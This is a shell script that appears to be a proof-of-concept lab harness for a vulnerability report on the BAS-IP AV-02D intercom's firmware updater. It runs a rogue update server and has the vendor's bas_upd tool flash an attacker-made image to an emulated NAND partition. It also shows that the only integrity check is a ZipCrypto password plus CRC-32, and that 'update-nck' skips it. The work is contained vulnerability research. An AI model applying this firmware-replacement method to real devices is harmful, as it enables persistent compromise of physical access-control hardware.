#!/bin/sh
# Guest-side PoC steps for BAS-IP AV-02D (B02-09), executed inside the emulated
# device through the lab shell:   sh /lab/guest_poc.sh <D|A|B|C>
#
# /lab holds the attacker-made OTA bundle (poc/emu/build_guest.sh copies
# poc/good/* there). The unmodified vendor updater /var/bin/bas_upd (the copy
# init.rc makes of /dnake/bin/bas_upd) is driven exactly the way the vendor
# web backend "desktop" drives it: cwd /dnake/data, LD_LIBRARY_PATH=/dnake/lib.
#
# Lab stand-ins (nothing in bas_upd is modified):
#   /dev/block/nande   -> second virtio disk /dev/vdb (64 MiB), a real block
#                         device standing in for the NAND "system" partition
#   reboot             -> PATH shim that logs instead of rebooting the VM
#   127.0.0.1:8080     -> rogue update server (busybox httpd, guest loopback)
export PATH=/tmp/shim:/var/bin:/dnake/bin:$PATH
export LD_LIBRARY_PATH=/dnake/lib:/system/lib
cd /dnake/data
IMGBYTES=16600000
nande_hash() { dd if=/dev/block/nande bs=$IMGBYTES count=1 2>/dev/null | sha256sum | cut -c1-64; }
nande_reset() { dd if=/dev/zero of=/dev/block/nande bs=1048576 count=32 2>/dev/null; }
log() { tr '\r' '\n' < /tmp/poc.out | grep -v "^$" | grep -v "Total\|Dload\|--:--"; }

setup() {
    [ -b /dev/block/nande ] || { nande_reset; ln -s /dev/vdb /dev/block/nande; }
    mkdir -p /tmp/shim
    printf '#!/bin/sh\necho "[lab] reboot intercepted: $*"\n' > /tmp/shim/reboot
    chmod 755 /tmp/shim/reboot
    pidof httpd >/dev/null || { /bin/httpd -f -vv -p 127.0.0.1:8080 -h /lab > /tmp/poc-httpd.log 2>&1 & sleep 1; }
}

case "$1" in
D)  # full OTA flow against the rogue update server (plain HTTP)
    setup
    mkdir -p /dnake/data/update
    nande_reset
    echo "== attacker image  /lab/ota.img      $(sha256sum /lab/ota.img | cut -c1-64)"
    echo "== attacker package /lab/poc-ota.img  $(sha256sum /lab/poc-ota.img | cut -c1-64) ($(stat -c %s /lab/poc-ota.img) bytes)"
    echo "== before: /dev/block/nande  $(nande_hash)"
    : > /tmp/poc-httpd.log
    echo "== \$ cd /dnake/data && bas_upd update http://127.0.0.1:8080/version.json"
    bas_upd update http://127.0.0.1:8080/version.json > /tmp/poc.out 2>&1; echo "[rc=$?]"
    log | tail -12
    echo "== rogue update server log"; grep url /tmp/poc-httpd.log | tr -s ' '
    echo "== after:  /dev/block/nande  $(nande_hash)"
    dd if=/dev/block/nande bs=$IMGBYTES count=1 2>/dev/null | cmp - /lab/ota.img && echo "== cmp: partition content IDENTICAL to attacker image"
    echo "== partition starts with:"; dd if=/dev/block/nande bs=110 count=1 2>/dev/null; echo
    ;;
A)  # "check" = the only verification step: ZipCrypto password + CRC-32
    setup; mkdir -p /dnake/data/update; rm -f /dnake/data/update/*
    cp /lab/poc-ota.img /dnake/data/update/poc-ota.img
    echo "== \$ bas_upd check   (attacker package in /dnake/data/update)"
    bas_upd check > /tmp/poc.out 2>&1; echo "[rc=$?]"; log | tail -6
    ;;
B)  # one flipped ciphertext byte -> the only integrity check that exists fires
    setup; mkdir -p /dnake/data/update; rm -f /dnake/data/update/*
    cp /lab/poc-ota.img /dnake/data/update/bad-ota.img
    printf '\101' | dd of=/dnake/data/update/bad-ota.img bs=1 seek=900000 conv=notrunc 2>/dev/null
    echo "== \$ bas_upd check   (same package, 1 byte of the image member changed)"
    bas_upd check > /tmp/poc.out 2>&1; echo "[rc=$?]"; log | tail -6
    ;;
C)  # "update-nck" = update from file WITHOUT check: the damaged package is flashed anyway
    setup; mkdir -p /dnake/data/update; rm -f /dnake/data/update/*
    cp /lab/poc-ota.img /dnake/data/update/bad-ota.img
    printf '\101' | dd of=/dnake/data/update/bad-ota.img bs=1 seek=900000 conv=notrunc 2>/dev/null
    nande_reset
    echo "== \$ bas_upd update-nck   (damaged package, no check)"
    bas_upd update-nck > /tmp/poc.out 2>&1; echo "[rc=$?]"; log | tail -8
    echo "== after:  /dev/block/nande  $(nande_hash)"
    dd if=/dev/block/nande bs=$IMGBYTES count=1 2>/dev/null | cmp - /lab/ota.img || echo "== cmp: partition differs from the original image at the corrupted byte"
    ;;
*)  echo "usage: sh /lab/guest_poc.sh D|A|B|C";;
esac
